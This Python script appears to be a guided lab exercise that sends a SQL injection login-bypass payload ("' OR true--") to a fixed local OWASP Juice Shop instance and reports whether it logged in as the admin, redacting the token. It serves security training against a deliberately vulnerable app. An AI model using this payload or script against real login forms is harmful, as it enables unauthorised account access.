"""Guided SQL injection exercise against the fixed local OWASP Juice Shop lab.

This script never accepts a URL, host, port, payload, or command from a caller.
It prints only whether the lab accepted the training payload; authentication
tokens and response bodies are deliberately redacted.
"""
from __future__ import annotations

import json
import time
import urllib.error
import urllib.request


BASE_URL = "http://juice-shop:3000"
LOGIN_URL = f"{BASE_URL}/rest/user/login"
PAYLOAD = {
    "email": "' OR true--",
    "password": "training-password-invalid",
}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None

def _response_indicates_ready(opener) -> bool:
    """Treat HTTP redirects as readiness; redirect following is disabled."""
    try:
        with opener.open(f"{BASE_URL}/", timeout=1) as response:
            return 200 <= response.status < 400
    except urllib.error.HTTPError as exc:
        return 200 <= exc.code < 400
    except (OSError, urllib.error.URLError):
        return False


def _is_expected_training_success(status_code: int, body: object) -> bool:
    if status_code != 200 or not isinstance(body, dict):
        return False
    authentication = body.get("authentication")
    if not isinstance(authentication, dict):
        return False
    token = authentication.get("token")
    return (
        isinstance(token, str)
        and bool(token)
        and authentication.get("umail") == "admin@juice-sh.op"
    )


def main() -> int:
    opener = urllib.request.build_opener(NoRedirect)
    ready = False
    deadline = time.monotonic() + 90
    while time.monotonic() < deadline:
        ready = _response_indicates_ready(opener)
        if ready:
            break
        time.sleep(0.5)
    if not ready:
        print(json.dumps({"target": "lab:juice-shop-01", "status": "unavailable"}))
        return 3

    request = urllib.request.Request(
        LOGIN_URL,
        data=json.dumps(PAYLOAD).encode("utf-8"),
        headers={"Content-Type": "application/json", "Accept": "application/json"},
        method="POST",
    )
    status_code = 0
    response_data = b""
    try:
        with opener.open(request, timeout=8) as response:
            status_code = response.status
            response_data = response.read(32_768)
    except urllib.error.HTTPError as exc:
        status_code = exc.code
        response_data = exc.read(32_768)
    except (OSError, urllib.error.URLError):
        print(json.dumps({"target": "lab:juice-shop-01", "status": "request_failed"}))
        return 4

    try:
        body = json.loads(response_data.decode("utf-8", "replace"))
    except (ValueError, UnicodeDecodeError):
        body = {}
    authentication = body.get("authentication") if isinstance(body, dict) else None
    token = authentication.get("token") if isinstance(authentication, dict) else None
    user_email = authentication.get("umail") if isinstance(authentication, dict) else None
    succeeded = _is_expected_training_success(status_code, body)
    print(json.dumps({
        "target": "lab:juice-shop-01",
        "http_status": status_code,
        "scenario": "guided_sql_injection_login",
        "authentication_success": succeeded,
        "expected_training_identity": "admin@juice-sh.op",
        "returned_identity": user_email if succeeded else None,
        "token": "[REDACTED]" if succeeded else None,
    }, ensure_ascii=False))
    return 0 if succeeded else 2


if __name__ == "__main__":
    raise SystemExit(main())
